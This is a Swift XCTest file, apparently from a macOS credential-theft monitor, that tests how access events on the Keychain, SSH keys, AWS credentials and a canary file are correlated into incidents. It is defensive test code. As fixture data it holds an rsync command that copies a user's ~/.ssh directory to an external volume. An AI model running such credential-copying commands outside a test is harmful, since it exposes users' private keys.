        let backupdBirth: UInt64 = 1_766_539_000_000_000

        // 1. Routine allowed owner/daemon events never produce incidents
        let allowedBackupEvents = (0..<3).reversed().map { idx in
            AccessEvent(
                timestamp: base.addingTimeInterval(Double(idx)),
                actor: ProcessInfoRecord(
                    pid: 310,
                    ppid: 1,
                    executablePath: "/System/Library/CoreServices/backupd.bundle/Contents/Resources/backupd",
                    processName: "backupd",
                    codeSignature: backupdSig,
                    startTimeMicroseconds: backupdBirth
                ),
                vaultID: "pm.keychain",
                vaultName: "macOS Keychain",
                vaultCategory: .passwordManager,
                touchedPath: "/Users/test/Library/Keychains/login.keychain-db",
                verdict: .allowed,
                threatKind: .ownerAccess,
                reason: "Allowed system backup",
                detectionLayer: "VNode/libproc"
            )
        }
        XCTAssertTrue(IncidentCorrelator.correlate(events: allowedBackupEvents).isEmpty)

        // 2. Watch Only observations of verified macOS backupd across 3 custom vaults stay .low severity
        let watchedCustomVaults = ["custom.finance", "custom.tax", "custom.contracts"]
        let watchedBackupEvents = watchedCustomVaults.enumerated().reversed().map { idx, vaultID in
            AccessEvent(
                timestamp: base.addingTimeInterval(10 + Double(idx)),
                actor: ProcessInfoRecord(
                    pid: 310,
                    ppid: 1,
                    executablePath: "/System/Library/CoreServices/backupd.bundle/Contents/Resources/backupd",
                    processName: "backupd",
                    codeSignature: backupdSig,
                    startTimeMicroseconds: backupdBirth
                ),
                vaultID: vaultID,
                vaultName: "Custom \(idx)",
                vaultCategory: .custom,
                touchedPath: "/Users/test/Documents/Vault\(idx)/file.pdf",
                verdict: .watched,
                threatKind: .unauthorizedVaultAccess,
                reason: "Watch Only custom vault",
                detectionLayer: "VNode/libproc"
            )
        }
        let backupIncidents = IncidentCorrelator.correlate(events: watchedBackupEvents)
        XCTAssertEqual(backupIncidents.count, 1)
        let backupIncident = try XCTUnwrap(backupIncidents.first)
        XCTAssertTrue(backupIncident.isVerifiedSystemService)
        XCTAssertEqual(backupIncident.severity, .low, "Verified macOS backup service must not inflate severity")
        XCTAssertTrue(backupIncident.signals.contains { $0.kind == .systemServiceContext })
        XCTAssertEqual(IncidentInvestigation(incident: backupIncident).recoverySteps.map(\.kind), [.verifyActivity])

        // 3. Local rsync copy to /Volumes/ExternalBackup and tar extraction (`-xf`) do not trigger network or archive creation signals
        let backupScriptAnc = AncestorProcess(
            pid: 9800,
            name: "bash",
            executablePath: "/bin/bash",
            scriptPath: "/Users/test/bin/local-backup.sh",
            startTimeMicroseconds: 1_766_540_100_000_000,
            isInteractiveShell: false
        )
        let localRsync = AccessEvent(
            timestamp: base.addingTimeInterval(20),
            actor: ProcessInfoRecord(
                pid: 9801,
                ppid: 9800,
                executablePath: "/usr/bin/rsync",
                processName: "rsync",
                arguments: ["/usr/bin/rsync", "-a", "/Users/test/.ssh/", "/Volumes/ExternalBackup/ssh/"],
                ancestry: [backupScriptAnc],
                codeSignature: appleSig,
                startTimeMicroseconds: 1_766_540_101_000_000
            ),
            vaultID: "shell.ssh",
            vaultName: "SSH Keys",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.ssh/id_ed25519",
            verdict: .watched,
            threatKind: .unauthorizedVaultAccess,
            reason: "Watched local rsync"
        )
        let tarExtract = AccessEvent(
            timestamp: base.addingTimeInterval(21),
            actor: ProcessInfoRecord(
                pid: 9802,
                ppid: 9800,
                executablePath: "/usr/bin/tar",
                processName: "tar",
                arguments: ["/usr/bin/tar", "-xf", "/Volumes/ExternalBackup/restore.tar"],
                ancestry: [backupScriptAnc],
                codeSignature: appleSig,
                startTimeMicroseconds: 1_766_540_102_000_000
            ),
            vaultID: "shell.ssh",
            vaultName: "SSH Keys",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/test/.ssh/known_hosts",
            verdict: .watched,
            threatKind: .unauthorizedVaultAccess,
            reason: "Watched tar extract"
        )
        let localBackupInc = try XCTUnwrap(IncidentCorrelator.correlate(events: [tarExtract, localRsync]).first)
        XCTAssertFalse(localBackupInc.hasNetworkObservation, "Local /Volumes rsync copy must not be flagged as remote network activity")
        XCTAssertFalse(localBackupInc.hasArchiveActivity, "tar -xf extraction must not be flagged as archive creation")
        XCTAssertEqual(localBackupInc.severity, .low)
    }

    @MainActor
    func testCorrelationIsObservationOnlySendsNoProcessSignalsAndRespectsPurge() throws {
        let tempDir = FileManager.default.temporaryDirectory
            .appendingPathComponent("ThieftBlock-INC-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: tempDir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: tempDir) }

        let interceptor = ProcessInterceptor()
        let coordinator = ProtectionCoordinator(
            homeDirectory: tempDir.path,
            storageDirectory: tempDir.appendingPathComponent("storage", isDirectory: true),
            interceptor: interceptor,
            autoStartMonitoring: false
        )

        // Spawn a real live child process and ensure correlating a high-severity burst referencing its PID
        // never suspends or terminates the process.
        let child = Process()
        child.executableURL = URL(fileURLWithPath: "/bin/sleep")
        child.arguments = ["30"]
        try child.run()
        let livePID = child.processIdentifier
        defer {
            if child.isRunning { child.terminate() }
        }

        let stamp = try XCTUnwrap(ProcessInspector.queryActivityStamp(for: livePID))
        let birthUs = stamp.startSec * 1_000_000 + stamp.startUsec
        let now = Date()

        for (offset, vault) in [(0.0, "shell.ssh"), (1.0, "shell.aws"), (2.0, "canary.honeypot")] {
            let ev = AccessEvent(
                timestamp: now.addingTimeInterval(offset),
                actor: ProcessInfoRecord(
                    pid: livePID,
                    executablePath: "/bin/sleep",
                    processName: "sleep",
                    codeSignature: appleSig,
                    startTimeMicroseconds: birthUs
                ),
                vaultID: vault,
                vaultName: vault,
                vaultCategory: vault == "canary.honeypot" ? .canaryTrap : .shellCredential,
                touchedPath: "\(tempDir.path)/\(vault)",
                verdict: .watched,
                threatKind: vault == "canary.honeypot" ? .canaryTripwire : .unauthorizedVaultAccess,
                reason: "Watch Only observation"
            )
            coordinator.ingestDetectedEvent(ev)
        }

        let timeline = AccessLogGrouping.timeline(
            events: coordinator.accessLog,
            markers: coordinator.activityMarkers,
            groupByApp: true,
            correlateIncidents: true
        )
        let incidents = timeline.compactMap { item -> BehavioralIncident? in
            if case .incident(let inc) = item { return inc }
            return nil
        }
        XCTAssertEqual(incidents.count, 1)
        XCTAssertEqual(incidents.first?.severity, .high)

        // Live process must remain completely untouched (running, unsuspended)
        XCTAssertTrue(child.isRunning)
        XCTAssertFalse(interceptor.isProcessSuspended(pid: livePID))
        XCTAssertTrue(interceptor.currentlyHeldPIDs().isEmpty)

        // Bounded time window: events > 45s apart split into distinct incidents
        let laterBurst1 = AccessEvent(
            timestamp: now.addingTimeInterval(120),
            actor: ProcessInfoRecord(
                pid: livePID,
                executablePath: "/bin/sleep",
                processName: "sleep",
                codeSignature: appleSig,
                startTimeMicroseconds: birthUs
            ),
            vaultID: "shell.ssh",
            vaultName: "SSH Keys",
            vaultCategory: .shellCredential,
            touchedPath: "\(tempDir.path)/ssh1",
            verdict: .watched,
            threatKind: .unauthorizedVaultAccess,
            reason: "Later burst 1"
        )
        let laterBurst2 = AccessEvent(
            timestamp: now.addingTimeInterval(122),
            actor: ProcessInfoRecord(
                pid: livePID,
                executablePath: "/bin/sleep",
                processName: "sleep",
                codeSignature: appleSig,
                startTimeMicroseconds: birthUs
            ),
            vaultID: "shell.ssh",
            vaultName: "SSH Keys",
            vaultCategory: .shellCredential,
            touchedPath: "\(tempDir.path)/ssh2",
            verdict: .watched,
            threatKind: .unauthorizedVaultAccess,
            reason: "Later burst 2"
        )
        coordinator.ingestDetectedEvent(laterBurst1)
        coordinator.ingestDetectedEvent(laterBurst2)

        let splitIncidents = IncidentCorrelator.correlate(events: coordinator.accessLog)
        XCTAssertEqual(splitIncidents.count, 2, "Observations separated by more than the bounded gap window must form separate incidents")

        // Purging the activity log removes all correlated events cleanly
        coordinator.purgeActivityLog()
        XCTAssertTrue(coordinator.accessLog.isEmpty)
        XCTAssertTrue(IncidentCorrelator.correlate(events: coordinator.accessLog).isEmpty)
    }
}
